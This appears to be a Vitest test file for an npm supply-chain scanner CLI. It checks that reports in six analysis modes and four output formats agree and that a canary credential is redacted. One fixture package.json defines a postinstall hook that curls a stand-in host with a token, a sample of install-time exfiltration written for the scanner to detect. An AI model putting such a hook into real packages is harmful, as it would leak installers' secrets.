import { createHash } from 'node:crypto';
import { mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { runCli } from '../src/cli.js';

const formats = ['json', 'html', 'markdown', 'sarif'] as const;
const modes = ['package', 'javascript', 'dependencies', 'hash', 'integrity', 'supply-chain-threats'] as const;

describe('standalone report CLI matrix', () => {
  const directories: string[] = [];
  afterEach(async () => {
    vi.restoreAllMocks();
    process.exitCode = 0;
    await Promise.all(directories.splice(0).map((directory) => rm(directory, { recursive: true, force: true })));
  });

  it('writes equivalent positive-finding canonical results for all 24 mode-format combinations', async () => {
    const directory = await mkdtemp('/private/tmp/npm-sentinel-report-matrix-');
    directories.push(directory);
    const packagePath = join(directory, 'package.json');
    const javascriptPath = join(directory, 'setup.js');
    const lockfilePath = join(directory, 'package-lock.json');
    const artifactPath = join(directory, 'package.tgz');
    const contextPath = join(directory, 'context.json');
    const canary = 'MATRIX-SYNTHETIC-CREDENTIAL-7f39';
    await writeFile(packagePath, JSON.stringify({ name: 'matrix-fixture', version: '1.0.0', scripts: { postinstall: `curl https://example.invalid/x token=${canary}` }, dependencies: { 'odd-pkg': 'git+https://example.invalid/repo.git' } }));
    await writeFile(javascriptPath, `eval("inert"); const token = "${canary}";`);
    await writeFile(lockfilePath, JSON.stringify({ name: 'matrix-fixture', version: '1.0.0', lockfileVersion: 3,
      packages: { '': { name: 'matrix-fixture', version: '1.0.0', dependencies: { 'odd-pkg': 'git+https://example.invalid/repo.git' } },
        'node_modules/odd-pkg': { name: 'odd-pkg', version: '1.0.0', resolved: 'https://example.invalid/odd-pkg.tgz' } } }));
    const artifactBytes = Buffer.from('harmless synthetic artifact');
    await writeFile(artifactPath, artifactBytes);
    const expectedMismatch = `sha512-${createHash('sha512').update('different harmless artifact').digest('base64')}`;
    await writeFile(contextPath, JSON.stringify({ packageIdentity: { name: 'matrix-fixture', version: '1.0.0' }, packageJson: 'package.json' }));

    const invocations: ReadonlyArray<readonly [typeof modes[number], string[]]> = [
      ['package', [packagePath]], ['javascript', ['--js', javascriptPath, '--script']],
      ['dependencies', ['--deps', packagePath, '--lockfile', lockfilePath]], ['hash', ['--hash', artifactPath]],
      ['integrity', ['--integrity', artifactPath, '--expected', expectedMismatch]], ['supply-chain-threats', ['--threats', '--context', contextPath]],
    ];
    const logger = vi.spyOn(console, 'log').mockImplementation(() => undefined);
    const errorLogger = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    const canonical = new Map<string, Record<string, unknown>>();
    const outputByMode = new Map<string, string[]>();

    for (const [mode, args] of invocations) {
      const outputs: string[] = [];
      for (const format of formats) {
        process.exitCode = 0;
        const outputPath = join(directory, `report-${mode}.${format}`);
        await runCli([...args, '--format', format, '--output', outputPath]);
        expect(process.exitCode, `${mode}/${format} exit code; ${JSON.stringify(errorLogger.mock.calls)}`).toBe(0);
        const output = await readFile(outputPath, 'utf8');
        expect(output.length, `${mode}/${format} output`).toBeGreaterThan(0);
        expect(output).not.toContain(canary);
        expect(output).toContain('Unknown');
        outputs.push(output);
        if (format === 'json') canonical.set(mode, JSON.parse(output) as Record<string, unknown>);
        if (format === 'sarif') {
          const sarif = JSON.parse(output) as { runs: Array<{ results: Array<{ ruleId: string }>; properties: Record<string, unknown> }> };
          expect(sarif.runs[0]?.properties.analysisMode).toBe(mode);
          expect(sarif.runs[0]?.properties.malwareVerdict).toBe('Unknown');
        }
      }
      outputByMode.set(mode, outputs);
    }

    expect(errorLogger).not.toHaveBeenCalled();
    expect(logger).not.toHaveBeenCalled();
    for (const mode of modes) {
      const report = canonical.get(mode)!;
      expect(report.analysisMode).toBe(mode);
      expect(report.malwareVerdict).toBe('Unknown');
      const risk = report.riskAssessment as { finalScore: number; riskLevel: string };
      expect(risk.finalScore).toBeGreaterThanOrEqual(0);
      expect(risk.finalScore).toBeLessThanOrEqual(100);
      const findings = report.baseFindings as Array<{ ruleId: string }>;
      const expectedRulePrefix = mode === 'package' ? 'NPM-' : mode === 'javascript' ? 'JS-' : mode === 'dependencies' ? 'DEP-' : mode === 'integrity' ? 'INT-' : mode === 'supply-chain-threats' ? 'NPM-' : undefined;
      if (expectedRulePrefix !== undefined) expect(findings.some((finding) => finding.ruleId.startsWith(expectedRulePrefix))).toBe(true);
      if (mode === 'hash') expect(findings).toEqual([]);
      if (mode === 'hash') expect((report.packageIdentities as { observed: string | null }).observed).toBeNull();
      if (mode === 'hash') expect((report.integrity as { status: string }).status).toBe('unverified');
      if (mode === 'integrity') expect((report.integrity as { status: string }).status).toBe('analyzed');
      if (mode === 'supply-chain-threats') {
        expect(report.dependencyReachability).toMatchObject({ available: true });
        expect(report.dependencyGraph).toMatchObject({ status: 'unavailable', nodeCount: null, edgeCount: null });
      }
      if (mode === 'supply-chain-threats') expect((report.threats as unknown[]).length).toBeGreaterThan(0);
      const outputs = outputByMode.get(mode)!;
      const score = String(risk.finalScore);
      for (const output of outputs.slice(1)) expect(output).toContain(score);
      for (const finding of findings) {
        for (const [index, output] of outputs.slice(1).entries()) {
          const marker = index === 1 ? finding.ruleId.replace(/[\\`*_{}\[\]()#+.!|~^-]/g, '\\$&') : finding.ruleId;
          expect(output).toContain(marker);
        }
      }
      for (const status of Object.values(report.analysisAvailability as Record<string, string>)) {
        if (status !== 'not-applicable') for (const [index, output] of outputs.slice(1).entries()) {
          const marker = index === 1 ? status.replace(/[\\`*_{}\[\]()#+.!|~^-]/g, '\\$&') : status;
          expect(output).toContain(marker);
        }
      }
      const integrityStatus = (report.integrity as { status: string }).status;
      for (const [index, output] of outputs.slice(1).entries()) {
        const marker = index === 1 ? integrityStatus.replace(/[\\`*_{}\[\]()#+.!|~^-]/g, '\\$&') : integrityStatus;
        expect(output).toContain(marker);
      }
    }
    expect(invocations).toHaveLength(6);
    expect(formats).toHaveLength(4);
  });
});
